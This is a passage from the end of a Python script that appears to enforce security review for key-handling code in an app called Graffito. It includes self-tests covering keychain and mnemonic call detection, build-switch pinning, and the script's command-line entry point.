                "keychain::load_secret": "let s = keychain::load_secret(ACCOUNT)?;",
                "keychain::reveal_secret": "let s = keychain::reveal_secret(ACCOUNT)?;",
                "keychain::delete_secret": "keychain::delete_secret(ACCOUNT)?;",
                "store_secret": "store_secret_protected(ACCOUNT, s, false)?;",
                "tweaked_seckey": "let k = id.tweaked_seckey;",
                "pending_mnemonic =": "st.keys.pending_mnemonic = Some(p);",
                "generate_mnemonic": "let m = generate_mnemonic(12)?;",
                "derive_spending_key": "let k = derive_spending_key(&m, net)?;",
            }
            for name, line in calls.items():
                code, out = kc({"src/a.rs": "fn f() {\n    %s\n}\n" % line})
                expect("key-call: %s in an unlisted production file is a problem, named with its line" % name,
                       (code, "src/a.rs:2:" in out), (1, True))
                expect("key-call: %s in a listed file passes" % name, kc({"src/a.rs": line + "\n"}, listed="src/a.rs\n")[0], 0)
            for path in ("src/tests/t.rs", "graffito-shell/tests/t.rs", "app-core/examples/cli.rs", "src/app/x_tests.rs",
                         "graffito-ffi/src/real_tests.rs", "android/app/src/androidTest/X.kt", "android/app/src/test/Y.kt",
                         "apple/GraffitoTests/ZTests.swift", "uitests/a.rs"):
                expect("key-call: a test or example file is skipped: " + path, kc({path: "store_secret(a, b, c);\n"})[0], 0)
            for line in ("// calls store_secret on save", "/// derive_spending_key is not called here", "if pending_mnemonic == None {}",
                         "if pending_mnemonic != None {}", "pending_mnemonic => 1,"):
                expect("key-call: %r is not a key call" % line, kc({"src/a.rs": line + "\n"})[0], 0)
            for line in ("    *slot = keychain::load_secret(A)?;", "/* x */ store_secret(a, b, c);", "   * generate_mnemonic"):
                expect("key-call: %r is checked (only // lines are skipped)" % line, kc({"src/a.rs": line + "\n"})[0], 1)
            expect("key-call: a key call with a trailing comment still counts",
                   kc({"src/a.rs": "store_secret(a, b, c); // saved here\n"})[0], 1)
            expect("key-call: a .kt, .swift, .java and .slint file is checked",
                   kc({"a/A.kt": "generate_mnemonic()\n", "a/B.swift": "generate_mnemonic()\n", "a/C.java": "generate_mnemonic();\n",
                       "a/d.slint": "// x\ngenerate_mnemonic\n"})[0], 4)
            # There is no per-line exemption: the old `// key-review: exempt <reason>` marker is just a trailing comment now.
            marked = "store_secret(a, b, c); // key-review: exempt the boot probe writes a sentinel, never key material\n"
            code, out = kc({"src/a.rs": marked})
            expect("key-call: a line marked `key-review: exempt` still fails", (code, "src/a.rs:1: store_secret" in out), (1, True))
            expect("key-call: the same line in a listed file passes", kc({"src/a.rs": marked}, listed="src/a.rs\n")[0], 0)
            code, out = kc({"src/a.rs": "store_secret(a, b, c);\n// key-review: exempt the line above saves a sentinel, never key material\n"})
            expect("key-call: a marker on the next line does not cover the call", code, 1)
            expect("key-call: a named generated file is skipped", key_call_lint(sweep_repo({"gen/g.rs": "store_secret(a);\n"}),
                   say=lambda _m: None, generated=("gen/g.rs",)), 0)
            r = sweep_repo({"src/gone.rs": "fn g() {}\n"})
            os.remove(os.path.join(r, "src", "gone.rs"))
            expect("key-call: a tracked file that cannot be read is a problem", key_call_lint(r, say=lambda _m: None), 1)
            # --lint itself runs the rule: a file the sweep exempts may still not make a key call.
            review = ("## 4. Key and encryption code\n\nThe paths: `notes-core/`\n\n"
                      "`scripts/key-paths.txt` is the machine-readable form\n")
            full = {"docs/REVIEW.md": review, ".github/workflows/key-review.yml": WORKFLOW_CANON,
                    "scripts/key-path-sweep.sh": "#!/bin/sh\n", "notes-core/a.rs": "// seed\n",
                    "src/a.rs": "store_secret(a, b, c);\n"}
            why = "src/a.rs a settings caption that names the keychain, no key handled\n"
            lines = []
            expect("key-call: --lint fails on a key call in a sweep-exempted file",
                   (lint(sweep_repo(full, exempt=why), say=lines.append, pins={}), any("key-call: src/a.rs:1:" in m for m in lines)), (False, True))
            full["src/a.rs"] = "store_secret(a, b, c); // key-review: exempt the boot probe writes a sentinel, never key material\n"
            expect("key-call: --lint still fails the same tree with the line marked", lint(sweep_repo(full, exempt=why), say=lambda _m: None, pins={}), False)
            full["src/a.rs"] = "let mnemonic = 1;\n"
            expect("key-call: --lint passes the tree once the call moves out", lint(sweep_repo(full, exempt=why), say=lambda _m: None, pins={}), True)
            for t, want in (("src/x_test.rs", True), ("src/FooTest.kt", True), ("src/test.rs", True), ("src/contest.rs", False),
                            ("src/testing.rs", False), ("src/latest/a.rs", False), ("graffito-shell/src/app/mod.rs", False)):
                expect("is_test_source(%s)" % t, is_test_source(t), want)

        @case
        def switch_cases():
            real, repo = {}, os.path.dirname(HERE)
            for f in SWITCH_LINES:
                with open(os.path.join(repo, f), encoding="utf-8") as fh:
                    real[f] = fh.read()

            def sl(files, listed="notes-core/\n"):
                lines = []
                return switch_lint(sweep_repo(files, listed=listed), say=lines.append), "\n".join(lines)

            expect("switch: the real build files are as pinned", sl(real), (0, ""))
            for f, pinned in SWITCH_LINES.items():
                for line in pinned:
                    gone = "\n".join(l for l in real[f].split("\n") if l.strip() != line)
                    expect("switch: %s without %r is a problem" % (f, line), sl(dict(real, **{f: gone}))[0], 1)
            gradle, ffi = "android/native/app/build.gradle.kts", "graffito-ffi/Cargo.toml"
            for f, old, new in (
                    (gradle, '.orNull == "true"', '.orNull != "false"'),
                    (gradle, "if (blockStoreOn) throw", "if (false && blockStoreOn) throw"),
                    (gradle, "dependsOn(verifyNoTestHooksRelease)", "// dependsOn(verifyNoTestHooksRelease)"),
                    (ffi, "[features]", '[features]\ndefault = ["block-store"]'),
                    ("graffito-platform/Cargo.toml", "[features]", '[features]\ndefault = ["block-store"]'),
                    ("scripts/build-bridge.sh", "CONTRACT=0; BLOCK=0", "CONTRACT=0; BLOCK=1")):
                changed = real[f].replace(old, new, 1)
                code, out = sl(dict(real, **{f: changed}))
                expect("switch: %s with %r is a problem that names the file" % (f, new),
                       (changed != real[f], code, f in out), (True, 1, True))
            for f, runs in SWITCH_RUNS.items():
                for run in runs:
                    expect("switch: the run from %r holds a pinned line" % run[0], any(l in SWITCH_LINES[f] for l in run), True)
                    # Each line of the run, taken out where the run stands (the same text can be elsewhere too).
                    lines = real[f].split("\n")
                    at = next(i for i, l in enumerate(lines) if l.strip() == run[0] and
                              [x.strip() for x in lines[i:] if x.strip() and not x.lstrip().startswith(("//", "#"))][:len(run)] == list(run))
                    for line in run:
                        n = next(i for i in range(at, len(lines)) if lines[i].strip() == line)
                        expect("switch: %s without %r in its run is a problem" % (f, line),
                               sl(dict(real, **{f: "\n".join(lines[:n] + lines[n + 1:])}))[0], 1)
            for f, old, new in (
                    (gradle, 'name.contains("Release") &&', 'name.contains("Releases") &&'),
                    (gradle, 'name.startsWith("pre"))', 'name.startsWith("pre")) && false'),
                    (gradle, "return libs.files.filter { f ->", "return libs.files.filter { f -> return emptyList()"),
                    (gradle, "val marker = text", "return emptyList()\n            val marker = text"),
                    ("scripts/build-bridge.sh", "  exit 2\nfi\nif [ $DO_APPLE = 0 ]", "  # exit 2\nfi\nif [ $DO_APPLE = 0 ]"),
                    ("scripts/build-bridge.sh", '--block-store=$BLOCK requested" >&2\n    rm -f "$SO"; ', '--block-store=$BLOCK requested" >&2\n    ')):
                changed = real[f].replace(old, new, 1)
                code, out = sl(dict(real, **{f: changed}))
                expect("switch: %s with %r in a run is a problem that says so" % (f, new),
                       (changed != real[f], code, "SWITCH_RUNS" in out), (True, 1, True))
            moved = "\n".join(l for l in real["scripts/build-bridge.sh"].split("\n") if l.strip() != "exit 1") + "\nexit 1\n"
            expect("switch: the exit elsewhere in the file does not count", sl(dict(real, **{"scripts/build-bridge.sh": moved}))[0], 1)
            for f, line in (("android/native/gradle.properties", "graffito.blockStore=true"), ("scripts/play-release.sh", "./gradlew -Pgraffito.blockStore=true x"),
                            (".cargo/config.toml", 'x = "build --all-features"'), ("graffito-shell/Cargo.toml", 'p = { path = "x", features = ["block-store"] }'),
                            ("Makefile", "\tcargo build --features block-store")):
                expect("switch: turned on in %s is a problem" % f, sl(dict(real, **{f: line + "\n"}))[0], 1)
            expect("switch: a comment, Markdown and a file on the key list pass",
                   sl(dict(real, **{"a.sh": "# block-store\n", "b.md": "block-store\n", "ci/c.yml": "run: --features block-store\n"}), listed="notes-core/\nci/\n")[0], 0)
            # Lines that stand there and do nothing.
            for f, first, last, before, after in (
                    (gradle, "        if (blockStoreOn) throw", "        val bad = with(", "        /*", "        */"),
                    (gradle, "        if (blockStoreOn) throw", "        val bad = with(", '        val off = """', '        """'),
                    (gradle, "tasks.configureEach {", "", "/* off", "*/"),
                    (gradle, "tasks.configureEach {", "", "if (false) {", "}"),
                    (gradle, "tasks.configureEach {", "", "if (!true) {", "}"),
                    ("scripts/build-bridge.sh", '  if [ "$HAS" != "$BLOCK" ]', "  if [ $CHECK = 0 ]; then\n    # Git", "  if false; then", "  fi"),
                    ("scripts/build-bridge.sh", '  if [ "$HAS" != "$BLOCK" ]', "  if [ $CHECK = 0 ]; then\n    # Git", "  while false; do", "  done"),
                    ("scripts/build-bridge.sh", '  if [ "$HAS" != "$BLOCK" ]', "  if [ $CHECK = 0 ]; then\n    # Git", "  : <<'X'", "X")):
                text = real[f]
                at = text.index(first)
                to = text.index(last, at) if last else len(text)
                code, out = sl(dict(real, **{f: text[:at] + before + "\n" + text[at:to] + after + "\n" + text[to:]}))
                expect("switch: a run of %s under %r is a problem that says so" % (f, before.strip()), (code, "can turn the lines" in out), (1, True))
            for f in SWITCH_LINES:
                rest = {k: v for k, v in real.items() if k != f}
                expect("switch: %s deleted is a problem that names it" % f, (lambda r: (r[0], f in r[1]))(sl(rest)), (1, True))
            other = {k: v for k, v in real.items() if k != "scripts/build-bridge.sh"}
            expect("switch: a pinned script under another name is two problems", sl(dict(other, **{"scripts/bridge.sh": real["scripts/build-bridge.sh"]}))[0], 2)
            expect("switch: a pinned file on the key list is still read", sl(dict(real, **{"scripts/build-bridge.sh": "exit 0\n"}), listed="notes-core/\nscripts/build-bridge.sh\n")[0], 1)
            gone = sweep_repo(real)
            os.remove(os.path.join(gone, gradle))
            expect("switch: deleted but still in git is a problem", switch_lint(gone, say=lambda _m: None), 1)

        @case
        def backup_call_cases():
            for name in ("key_backup_id", "key_backup_removed", "key_backup_ask", "key_cloud_backup"):
                for line in ("    let x = st.%s;" % name, '    config.remove("%s");' % name):
                    code, out = kc({"graffito-shell/src/app/new.rs": line + "\n"})
                    expect("key-call: %r is a problem" % line, (code, name in out), (1, True))
            for line in ("let (s, _) = listener.accept()?;", "    contacts.accepted();", "let accept_cards = 1;", "// people.accept(asks)"):
                expect("key-call: %r accepts no card" % line, kc({"src/a.rs": line + "\n"})[0], 0)
            for line in ("use graffito_shell::app::x::{cloud_backup_clear as c};", "    let ok = presence_gate(p);", "    let f = BackupFields::load(&v);",
                         "    let id = backup_id(&t);", "    let t = key_text(r);", "    remove_invalidated_key(a)?;"):
                expect("key-call: %r in an unlisted shell file is a problem" % line, kc({"graffito-shell/src/view/new.rs": line + "\n"})[0], 1)
                expect("key-call: %r in a listed one passes" % line, kc({"src/a.rs": line + "\n"}, listed="src/a.rs\n")[0], 0)

        @case
        def driver_key_call_cases():
            # The REAL driver file, so the exception and the driver cannot drift apart. Missing is a failure.
            try:
                with open(os.path.join(os.path.dirname(HERE), DRIVER_FILE), encoding="utf-8") as f:
                    driver = f.read()
            except OSError as e:
                expect("driver: %s can be read" % DRIVER_FILE, str(e), "")
                return
            last = driver.count("\n") + 1
            expect("driver: the file ends with a newline", driver.endswith("\n"), True)

            def with_line(line, path=DRIVER_FILE, text=driver):
                r = sweep_repo({path: text + line + "\n"})
                lines = []
                n = key_call_lint(r, say=lines.append)
                return n, [m for m in lines if m.startswith("key-call: %s:" % path)]

            expect("driver: the file as it is has no key call", with_line("")[0], 0)
            for line in (
                    "    let _ = keychain::identity_exists(KEYCHAIN_ACCOUNT);",
                    "    let _ = graffito_platform::keychain::load_rpc_creds(&url);",
                    "use graffito_platform::keychain as kc;",
                    "use graffito_platform::{keychain, presence};",
                    "use graffito_platform::*;",
                    "use graffito_platform;",
                    "use graffito_platform as gp;",
                    "use {graffito_platform, std::fmt};",
                    "use graffito_platform::presence;",
                    "    graffito_platform::data_protection::icloud_start_observer(|| {});",
                    "    data_protection::icloud_start_observer(|| {});",
                    "    let _ = st.keys.material.is_some();",
                    "    let _ = st.activate(&m, false);",
                    "    let _ = State::activate(st, &m, false);",
                    "    let m = app_key_env();",
                    "    let k = KeyState { material: None };",
                    "    let k = id.enc_key;",
                    "    let k = id.leaf_secret;",
                    "    let k = id.clone_fields();",
                    "    let k = kp.secret();",
                    "use graffito_platform::test_hooks_enabled;",
                    "    let _ = graffito_platform::device_auth();",
                    # each sanctioned line or call a second time
                    "use crate::app::boot_keys;",
                    "pub use crate::app::boot_keys::KEYCHAIN_WORKER_FAILED;",
                    "    boot_keys::boot_identity_from_env(st);",
                    "    boot_keys::unlock_saved(ctx, st.asks_to_unlock());",
                    "    boot_keys::probe_saved(ctx);",
                    "    boot_keys::sync_status(ctx);",
                    "    boot_keys::unlock_gated(ctx);",
                    "    boot_keys::watch_icloud(&ctx.poster);",
                    "    boot_keys::forget_icloud_target();",
                    # any other way to reach boot_keys
                    "    boot_keys::spawn_worker(|| {});",
                    "    let f = boot_keys::unlock_gated;",
                    "use crate::app::boot_keys as bk;",
                    "use crate::app::{boot_keys as bk};",
                    "use crate::app::boot_keys::{unlock_gated};",
                    "use crate::app::boot_keys::*;",
                    # nothing hides one
                    "    let x = 1; // then keychain::identity_exists",
                    '    let s = "keychain";',
                    "// */ keychain::identity_exists(A);",
                    '// "; keychain::identity_exists(A);',
                    "    let _ = st.keys /* x */ .material.is_some();",
                    "#[cfg(test)] mod t { fn f() { keychain::identity_exists(A); } }"):
                n, out = with_line(line)
                expect("driver: %r is a problem, named with its line" % line.strip(),
                       (n, bool(out) and out[0].startswith("key-call: %s:%d: " % (DRIVER_FILE, last))), (1, True))
            # Each line names one term only, and the lint must report that term, so a case cannot pass on another's hit.
            for line, term in (
                    ("    let _ = st.derive_leaf_value(f);", "derive_leaf_value"),
                    ("    let f = State::derive_leaf_value;", "derive_leaf_value"),
                    ("    let _ = st.r#derive_leaf_value(f);", "derive_leaf_value"),
                    ("    let k = id.mlkem_root();", "mlkem_root"),
                    ("    let f = AppIdentity::mlkem_root;", "mlkem_root"),
                    ("    let k = id.r#mlkem_root();", "mlkem_root"),
                    ("    let k = id.expect_full();", "expect_full"),
                    ("    let f = AppIdentity::expect_full;", "expect_full"),
                    ("    let k = id.r#expect_full();", "expect_full"),
                    ("    let k = id.full();", ".full("),
                    ("    let f = AppIdentity::full;", "::full"),
                    ("    let k = id.r#full();", ".full("),
                    ("    let f = AppIdentity::r#full;", "::full"),
                    ("    if let IdentityKeys::Watch { .. } = id.keys {}", "IdentityKeys"),
                    ("use app_core::identity::r#IdentityKeys as K;", "IdentityKeys"),
                    ("    let k: MlKemKeypair = x;", "MlKemKeypair"),
                    ("    let k: r#MlKemKeypair = x;", "MlKemKeypair"),
                    ("    let k = root.keypair(alg);", "keypair("),
                    ("    let k = root.r#keypair(alg);", "keypair("),
                    ("    let f = MlKemRoot::keypair;", "::keypair"),
                    ("    let k = app_core::pqkeys::receive_keypair(id, alg);", "receive_keypair"),
                    ("    let f = app_core::pqkeys::receive_secrets;", "receive_secrets"),
                    ("    let k = app_core::pqkeys::r#receive_secrets(id);", "receive_secrets"),
                    ("    let k = mlkem_secrets_for(id, None);", "mlkem_secrets_for"),
                    ("    let f = crate::app::mlkem_secrets_for;", "mlkem_secrets_for"),
                    ("    let k = r#mlkem_secrets_for(id, None);", "mlkem_secrets_for"),
                    ("    let k = kp.seed();", ".seed("),
                    ("    let k = kp.r#seed();", ".seed("),
                    ("    let f = Kp::seed;", "::seed"),
                    ("    let k = kp.expanded_secret();", ".expanded_secret("),
                    ("    let k = kp.r#expanded_secret();", ".expanded_secret("),
                    ("    let f = Kp::expanded_secret;", "::expanded_secret"),
                    ("    let k = kp.r#secret();", ".secret("),
                    ("    let k = kp.secret::<>();", ".secret::"),
                    ("    let f = Kp::secret;", "::secret"),
                    ("    let f = Kp::r#secret;", "::secret"),
                    ("    let k = st.material_for_test();", "_for_test"),
                    ("    let f = State::material_for_test;", "_for_test"),
                    ("    let k = st.r#dice_rolls_for_test();", "_for_test"),
                    ("    let k = parse_key_material(t, net);", "parse_key_material"),
                    ("    let f = app_core::identity::parse_key_material;", "parse_key_material"),
                    ("    let k = r#parse_key_material(t, net);", "parse_key_material"),
                    ("use graffito_platform::device_auth;", "graffito_platform"),
                    ("    let f = graffito_platform::device_auth;", "graffito_platform"),
                    ("extern crate r#graffito_platform as gp;", "graffito_platform"),
                    ("    let f = State::activate;", "activate"),
                    ("    let _ = st.r#activate(&m, false);", "activate"),
                    ("    let _ = State::r#activate(st, &m, false);", "activate"),
                    ("    let _ = st.r#keys.r#material.is_some();", "keys.material"),
                    ("    r#boot_keys::unlock_gated(ctx);", "boot_keys"),
                    ("    open.change_people(|people| people.accept(*asks, name, true));", "people.accept("),
                    ("    let id = contacts .accept(asks, name, false)?;", "contacts .accept("),
                    ("    let f = Contacts::accept;", "Contacts::accept"),
                    ("    let f = <Contacts>::accept;", "Contacts>::accept"),
                    ("    files.write_contacts(&key, slot, &next)?;", "write_contacts"),
                    ("    let key = ContactsKey::from_key(m, net)?;", "ContactsKey"),
                    ("    asks.by_hand(all)?;", "by_hand"),
                    ("    contact.set_over(Over::Broken);", "set_over"),
                    ("    contact.set_not_recorded();", "set_not_recorded"),
                    ("    let f = Contacts::set_mine;", "set_mine"),
                    ("    boot_keys::r#unlock_saved(ctx, st.asks_to_unlock());", "boot_keys")):
                n, out = with_line(line)
                expect("driver: %r is a problem, as %r" % (line.strip(), term),
                       (n, bool(out) and out[0].startswith("key-call: %s:%d: %s in" % (DRIVER_FILE, last, term))), (1, True))
            for line, term in [("    let k = seedqr::decode(p);", "seedqr::"), ("    let k = passphrase::generate();", "passphrase::generate")] \
                    + [(form % name, name) for name in KEY_NAMES_RS for form in ("    let k = x.%s(y);", "    let f = X::r#%s;")]:
                n, out = with_line(line)
                expect("driver: %r is a problem, as %r" % (line.strip(), term),
                       (n, bool(out) and out[0].startswith("key-call: %s:%d: %s in" % (DRIVER_FILE, last, term))), (1, True))
            # The two modules whose functions have common names, reached through an import instead of the full path.
            # Each case holds the import and the call, and the import line is what is reported.
            for text, term in (
                    ("use app_core::seedqr as q;\n    let k = q::decode(p);", "seedqr"),
                    ("use app_core::r#seedqr as q;\n    let k = q::decode(p);", "seedqr"),
                    ("pub use app_core::seedqr;", "seedqr"),
                    ("use app_core::{seedqr as q, Error};\n    let k = q::decode(p);", "seedqr"),
                    ("use app_core::{\n    seedqr as q,\n    Error,\n};\n    let k = q::decode(p);", "seedqr"),
                    ("use app_core::seedqr::decode;\n    let k = decode(p);", "seedqr"),
                    ("use app_core::seedqr::{decode as d};\n    let k = d(p);", "seedqr"),
                    ("use app_core::seedqr::*;\n    let k = decode(p);", "seedqr"),
                    ("use app_core::*;\n    let k = seedqr::decode(p);", "seedqr"),
                    ("use app_core::*;\n    let k = 0..seedqr::decode(p);", "seedqr::"),
                    ("use app_core::*;\n    let k = &b[..seedqr::COMPACT_12];", "seedqr::"),
                    ("use app_core::passphrase as pw;\n    let k = pw::generate();", "passphrase as pw;"),
                    ("use app_core::r#passphrase as pw;\n    let k = pw::generate();", "passphrase as pw;"),
                    ("use app_core::{passphrase as pw, Error};\n    let k = pw::generate();", "passphrase as pw,"),
                    ("use app_core::{Error, passphrase as pw};\n    let k = pw::generate();", "passphrase as pw}"),
                    ("use app_core::passphrase::generate as g;\n    let k = g();", "passphrase::generate"),
                    ("use app_core::passphrase::{generate, MlKemLevel};\n    let k = generate();", "passphrase::{generate"),
                    ("use app_core::passphrase::{\n    MlKemLevel,\n    generate as g,\n};\n    let k = g();", "passphrase::{ MlKemLevel, generate"),
                    ("use app_core::{passphrase::{MlKemLevel, generate}, Error};\n    let k = generate();", "passphrase::{MlKemLevel, generate"),
                    ("use app_core::passphrase::{MlKemLevel::{L768, L1024}, generate};\n    let k = generate();", "passphrase::{MlKemLevel::{L768, L1024}, generate"),
                    ("use app_core::passphrase::{{MlKemLevel, generate}};\n    let k = generate();", "passphrase::{{MlKemLevel, generate"),
                    ("use app_core::passphrase::{MlKemLevel, {{Error}}, generate};\n    let k = generate();", "passphrase::{MlKemLevel, {{Error}}, generate"),
                    ("use app_core::passphrase::{\n    // \"}\n    generate,\n};\n    let k = generate();", "passphrase::{"),
                    ("use app_core::passphrase::{\n    // */ }\n    generate,\n};\n    let k = generate();", "passphrase::{"),
                    ("use app_core::passphrase::{self as pw};\n    let k = pw::generate();", "passphrase::{self as"),
                    ("use app_core::passphrase::*;\n    let k = generate();", "passphrase::*"),
                    ("use app_core::passphrase::{*};\n    let k = generate();", "passphrase::{*"),
                    ("use app_core::*;\n    let k = passphrase::generate();", "passphrase::generate"),
                    ("use app_core::passphrase /* x */ as pw;\n    let k = pw::generate();", "passphrase as pw;")):
                n, out = with_line(text)
                expect("driver: %r is a problem, as %r" % (text, term), (n, bool(out) and (": %s" % term) in out[0]), (1, True))
            for text in ("    let v = codec.decode(p);", "    let v = base64::decode(p);", "    let v = Uuid::generate();", "    let v = generate();",
                         "use app_core::passphrase::MlKemLevel;", "use app_core::passphrase::{MlKemLevel, GENERATED_BITS};\n    let v = generate();",
                         "use app_core::passphrase::{self, MlKemLevel};\n    let v = passphrase::check(p);",
                         "    let n = passphrase.len();", '    let id = "private-keys.seedqr-toggle";', "    v.reveal_show_seedqr = false;"):
                expect("driver: %r passes" % text, with_line(text)[0], 0)
            for f in KEY_STATE_FIELDS:
                expect("driver: KeyState.%s is a problem" % f, with_line("    let _ = &st.keys.%s;" % f)[0], 1)
            for text in ("    let _ = st\n        .keys\n        .material\n        .is_some();",
                         "    st.keys // the cache\n        .material.is_some();",
                         "use graffito_platform::\n    // the iCloud store\n    data_protection;"):
                expect("driver: %r, split over lines, is a problem" % text, with_line(text)[0], 1)

            # An allowed call does not hide another key call on its line.
            two = driver.replace("boot_keys::unlock_gated(ctx);", "boot_keys::unlock_gated(ctx); keychain::is_synced(A);")
            expect("driver: the shared-line case applies", two != driver, True)
            expect("driver: a key call beside an allowed call is a problem", with_line("", text=two)[0], 1)
            # The exception is the driver's alone.
            n, out = with_line("    boot_keys::unlock_gated(ctx);", path="graffito-shell/src/app/screens/x.rs", text="")
            expect("driver: the allowed call in another unlisted file is a problem", (n, len(out)), (1, 1))

            # Routine edits pass.
            for line in ("    ctx.after(Duration::from_millis(350), |s| s.refresh_async());", "pub const TICK: Duration = Duration::from_millis(350);",
                         "use crate::secret::Secret;", '    let s = r#"plain"#;', "    self.activated = true;"):
                expect("driver: the timer line %r passes" % line.strip(), with_line(line)[0], 0)
            for line in ("// The keychain is asked on a worker thread.", "    /// Reads the keychain through boot_keys::unlock_gated(ctx)."):
                expect("driver: the comment line %r passes" % line.strip(), with_line(line)[0], 0)

        @case
        def key_state_field_names():
            # The lint's field names are the REAL struct's: a new field must be added to KEY_STATE_FIELDS.
            try:
                with open(os.path.join(os.path.dirname(HERE), KEY_STATE_FILE), encoding="utf-8") as f:
                    src = f.read()
            except OSError as e:
                expect("key state: %s can be read" % KEY_STATE_FILE, str(e), "")
                return
            expect("key state: KEY_STATE_FIELDS equals the fields of KeyState", sorted(key_state_fields(src)), sorted(KEY_STATE_FIELDS))
            for add in ("    pub(in crate::app) extra: Option<a::B<(u8, C)>>,", "    extra: Box<dyn Fn(x: u8) -> u8>,", "    pub extra\n        : u8,",
                        "    #[doc(hidden)] pub(crate) r#extra: [u8; 32],"):
                more = src.replace("pub struct KeyState {\n", "pub struct KeyState {\n" + add + "\n")
                expect("key state: a new field %r is seen" % add, key_state_fields(more) - set(KEY_STATE_FIELDS), {"extra"})

        @case
        def bad_base():
            r = start()
            v, _ = run(r, base="nope")
            expect("bad base ref: error, not pass", v, None)

        _SCRATCH[0] = True
        try:
            fails.extend(run_cases(cases))

            def boom():
                raise Fatal("simulated git failure")
            expect("a git failure inside a case is a reported failure", run_cases([boom], say=lambda _m: None), ["boom"])
        finally:
            _SCRATCH[0] = False

    if fails:
        print("self-test FAILED: %s" % ", ".join(fails))
        return 1
    print("self-test ok")
    return 0


def main(argv=None):
    ap = argparse.ArgumentParser(description=__doc__.split("\n\n")[0])
    ap.add_argument("--base", default="origin/native-ui")
    ap.add_argument("--head", default="HEAD")
    ap.add_argument("--base-ref", default="", help="the PR's base branch name, to recognise the cutover PR")
    ap.add_argument("--head-ref", default="", help="the PR's head branch name, to recognise the cutover PR")
    ap.add_argument("--head-repo", default="", help="the PR's head repository (owner/name), for the cutover exemption")
    ap.add_argument("--this-repo", default="", help="this repository (owner/name)")
    ap.add_argument("--repo", default=os.path.dirname(HERE), help="the checkout to check (default: this script's repository)")
    ap.add_argument("--queue", action="store_true", help="--base..--head is a merge queue branch: check each queued PR against the state it merged into")
    ap.add_argument("--sweep", action="store_true", help="list source files that use key terms but are neither listed nor exempted")
    ap.add_argument("--self-test", action="store_true")
    ap.add_argument("--lint", action="store_true", help="key-paths.txt agrees with docs/REVIEW.md section 4, every path exists")
    args = ap.parse_args(argv)
    try:
        sys.stdout.reconfigure(errors="backslashreplace")
    except (AttributeError, ValueError):
        pass
    if args.self_test:
        return self_test()
    if args.lint:
        try:
            return 0 if lint(os.path.dirname(HERE)) else 1
        except (Fatal, OSError, ValueError) as e:
            print("error: %s" % e)
            return 2
    if args.sweep:
        try:
            return sweep(args.repo)
        except (Fatal, OSError) as e:
            print("error: %s" % e)
            return 2
    if is_cutover(args.base_ref, args.head_ref, args.head_repo, args.this_repo):
        print("cutover PR (native-ui into main): key-review gate not applied; docs/REVIEW.md section 7's security review covers this range")
        return 0
    try:
        run = check_queue if args.queue else check
        return 0 if run(args.repo, args.base, args.head, load_patterns(), base_name=args.base_ref or None) else 1
    except Fatal as e:
        print("error: %s" % e)
        return 2


if __name__ == "__main__":
    sys.exit(main())
